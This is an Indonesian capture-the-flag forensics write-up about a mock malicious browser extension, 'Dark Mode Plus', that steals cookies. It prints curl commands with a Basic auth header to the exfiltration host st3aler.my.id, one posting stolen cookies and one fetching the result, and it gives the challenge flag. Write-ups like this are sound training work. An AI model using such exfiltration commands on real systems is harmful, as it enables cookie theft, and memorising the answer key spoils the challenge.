# 🧪 Writeup

1. Unzip {soal}.zip
2. Check salah satu extension, akan ada malicious extension (Dark Mode Plus)
3. Cara kerja extension tersebut yaitu akan mengirimkan cookie ke server exfil, namun ini hanya mockup peserta tidak perlu melakukan instalasi ke browser sendiri
4. Pada file `manifest.json` ada field author => https://github.com/darkm0d3-dev
5. Pada file `background.js` ada informasi endpoint untuk mengirim cookie ke server exfil dengan auth basic tapisudah di Obfuscated `curl -X POST http://st3aler.my.id/send.php -H 'Authorization: Basic YWRtMDBuOmFkbTAwbg=='`
6. Di Github repository ada commit hapus file `r3sult001.php` => https://github.com/darkm0d3-dev/darkmode-plus
7. Flag bisa diakses `curl -X GET http://st3aler.my.id/r3sult001.php -H 'Authorization: Basic YWRtMDBuOmFkbTAwbg=='`


### Flag: BPJS{f0r3ns1cs_st3aler_to_d3v_r3p0_2025}
